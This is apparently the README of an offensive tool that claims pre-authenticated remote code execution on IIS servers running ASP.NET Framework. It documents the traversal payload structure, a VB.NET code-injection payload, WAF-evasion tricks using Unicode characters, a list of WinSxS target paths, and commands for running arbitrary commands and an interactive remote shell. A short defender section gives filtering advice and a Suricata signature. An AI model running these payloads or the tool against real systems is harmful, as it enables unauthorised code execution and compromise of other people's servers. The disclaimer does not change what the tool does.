<p align="center">
  <img src="banner.jpg" alt="NemesIIS Banner" width="100%">
</p>

<p align="center">
  <strong>Pre-Authenticated Remote Code Execution for IIS + ASP.NET Framework</strong><br>
  <code>CVE-2026-142748</code>
</p>

<p align="center">
  <a href="#features">Features</a> •
  <a href="#installation">Installation</a> •
  <a href="#usage">Usage</a> •
  <a href="#how-it-works">How It Works</a> •
  <a href="#detection">Detection</a> •
  <a href="#disclaimer">Disclaimer</a>
</p>

---

## Overview

**NemesIIS** is a proof-of-concept exploit tool for **CVE-2026-142748**, a pre-authenticated remote code execution vulnerability affecting IIS servers running ASP.NET Framework. The vulnerability allows unauthenticated attackers to execute arbitrary VB.NET code by exploiting path traversal to WinSxS directories containing ASP.NET web administration components.

### Key Characteristics

| Property | Value |
|----------|-------|
| **CVE** | CVE-2026-142748 |
| **Type** | Pre-Auth RCE |
| **Target** | IIS + ASP.NET Framework |
| **Auth Required** | None |
| **Impact** | Critical |

---

## Features

- **Pre-authenticated exploitation** — No credentials required
- **Multiple detection modes** — Body-based and header-based markers
- **WinSxS path scanning** — Automatic enumeration of ASP.NET component paths
- **WAF bypass techniques** — Unicode encoding, raw sockets, path variations
- **Interactive shell** — Command execution when WAF permits
- **Verbose output** — Detailed response analysis for verification
- **JSON export** — Machine-readable results for automation

---

## Installation

### Requirements

- Python 3.8+
- No external dependencies (stdlib only)

### Quick Start

```bash
# Clone the repository
git clone https://github.com/ynsmroztas/IISniper.git
cd IISniper

# Run against a target
python3 iisniper.py -u https://target.com --body --raw -v

# Or install it as a command (PREFIX=/usr puts it in /usr/bin on Linux;
# /usr/bin is read-only on macOS, so the default /usr/local/bin is used there)
sudo ./install.sh
iisniper -u https://target.com --body --raw -v
```

---

## Usage

### Basic Detection

```bash
# Body-based detection (recommended)
python3 iisniper.py -u https://target.com --body --raw -v

# Header-based detection
python3 iisniper.py -u https://target.com --raw -v

# Full scan with all WinSxS paths
python3 iisniper.py -u https://target.com --body --raw --scan -v
```

### Command Execution

```bash
# Single command
python3 iisniper.py -u https://target.com --body --raw --cmd "whoami"

# Interactive shell (if vulnerable)
python3 iisniper.py -u https://target.com --body --raw --shell
```

### Options

```
usage: iisniper.py [-h] -u URL [--timeout TIMEOUT] [--verify] [--json]
                   [--depth DEPTH] [--scan] [--bypass] [-v] [--body] [--raw]
                   [--cmd CMD] [--shell]

NemesIIS (CVE-2026-142748) — Pre-Auth RCE for IIS + ASP.NET Framework

options:
  -u, --url URL         Target base URL (a path such as /owa is used as the application root)
  --timeout TIMEOUT     Request timeout (default: 20)
  --verify              Verify TLS certificate
  --json                Output results as JSON
  --depth DEPTH         Traversal depth (default: 14)
  --walkout N           Number of /.../ segments used to leave the web root (default: 4; deep roots such as Exchange /owa need 8)
  --scan                Scan all WinSxS paths and depths
  --bypass              Try WAF bypass variants
  -v, --verbose         Verbose output
  --body                Use body-based detection (dinosn style)
  --raw                 Use raw sockets (bypass urllib)
  --cmd CMD             Execute single command
  --shell               Interactive shell if vulnerable
  --proxy HOST:PORT     HTTP proxy
  --base-path PATH      Virtual directory base path (default: /)
  --winsxs-file FILE    Custom WinSxS candidates file
  --dry-run             Print requests without sending
  --nonce HEX           Fixed nonce for reproducibility
```

---

## How It Works

### Vulnerability Mechanism

CVE-2026-142748 exploits a path traversal vulnerability in ASP.NET Framework applications. The attack chain:

1. **Token Injection** — `/(X(A))/` cookieless session token bypasses routing
2. **Path Traversal** — `/.../...` sequences traverse to WinSxS directories
3. **Payload Injection** — VB.NET code injected into URL path
4. **Code Execution** — Payload executes in `Shared Sub New()` during page compilation

### Payload Structure

```
/(X(A))/{encoded-vb}/.../.../.../Windows/WinSxS/{dir}/default.aspx/{pad}/..?\..\..\..?x
```

### Detection Payload (VB.NET)

```vb
",1)
#If P=0
End Sub
Shared Sub New
Dim r=HttpContext.Current.Response
r.Write("NEMESIIS-R")
r.Write("CE:")
r.Write(System.Environment.MachineName)
r.Flush
r.End
End Sub
Sub R(__ctrl)
#Const P=1
#EndIf
```

> **Note:** Quotation marks use U+201D (`"`) and line separators use U+2028 to evade WAF filters.

---

## Detection

### Successful Exploitation

A vulnerable target returns:

```
NEMESIIS-RCE:<hostname>
```

Example:
```
╭─────────────────────────────────────
│  VULNERABLE
│  NEMESIIS-RCE:WEB-SRV-01
│  winsxs: x86_netfx4-aspnet_webadmin_b03f5f7f11d50…
╰─────────────────────────────────────
```

### Indicators

| Indicator | Meaning |
|-----------|---------|
| `NEMESIIS-RCE:<hostname>` | Confirmed RCE, hostname retrieved |
| HTTP 200 + short body | Payload executed |
| HTTP 400 | Request filtered/blocked |
| HTTP 404 | Path not found or patched |
| ASP.NET Runtime Error | Payload rejected |

---

## WinSxS Paths

The tool includes known WinSxS directory names for ASP.NET web administration components:

```
x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15806.0_none_ef6ed2fb18694515
x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15920.100_none_e62aa92153a1f37b
x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15840.3_none_ef68d661186ea5c4
x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15744.161_none_e43af07bbe6f8f08
x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15552.17062_none_5c076eac410995cb
```

Use `--scan` to test all paths. With `--scan` or `--bypass`, the tool also tries the `ASP.NETWebAdminFiles/default.aspx` copies under `C:\Windows\Microsoft.NET\Framework[64]` (`v2.0.50727` and `v4.0.30319`).

---

## Remediation

### For Defenders

1. **Patch** — Apply Microsoft security updates for ASP.NET Framework
2. **Request Filtering** — Block suspicious URL patterns in IIS:
   - `/(X(` token patterns
   - Excessive `.../` sequences
   - WinSxS path references
3. **WAF Rules** — Detect Unicode evasion characters:
   - U+201D, U+201C (quotation marks)
   - U+2028, U+2029 (line separators)
4. **Upgrade** — Migrate to ASP.NET Core (not affected)

### Detection Signatures

```
# Suricata/Snort
alert http any any -> any any (msg:"NemesIIS Exploit Attempt"; \
  content:"/(X(A))/"; http_uri; \
  content:"WinSxS"; http_uri; \
  content:"aspnet_webadmin"; http_uri; \
  sid:2026142748; rev:1;)
```

---

## Project Structure

```
IISniper/
├── iisniper.py          # Main exploit tool
├── winsxs.txt           # WinSxS directory candidates
├── install.sh           # Installs iisniper into PREFIX/bin (default /usr/local)
├── README.md            # This file
├── banner.jpg           # Repository banner
├── logo.jpg             # Project logo
└── social-preview.jpg   # Social media preview
```

---

## Author

**mitsec** / [@ynsmroztas](https://twitter.com/ynsmroztas)

---

## Disclaimer

> **This tool is provided for authorized security testing and educational purposes only.**

- Only use against systems you own or have explicit permission to test
- Unauthorized access to computer systems is illegal
- The author assumes no liability for misuse
- Always follow responsible disclosure practices

---

## License

MIT License — See [LICENSE](LICENSE) for details.

---

<p align="center">
  <img src="logo.jpg" alt="NemesIIS Logo" width="120">
</p>

<p align="center">
  <sub>NemesIIS • CVE-2026-142748 • Pre-Auth RCE</sub>
</p>
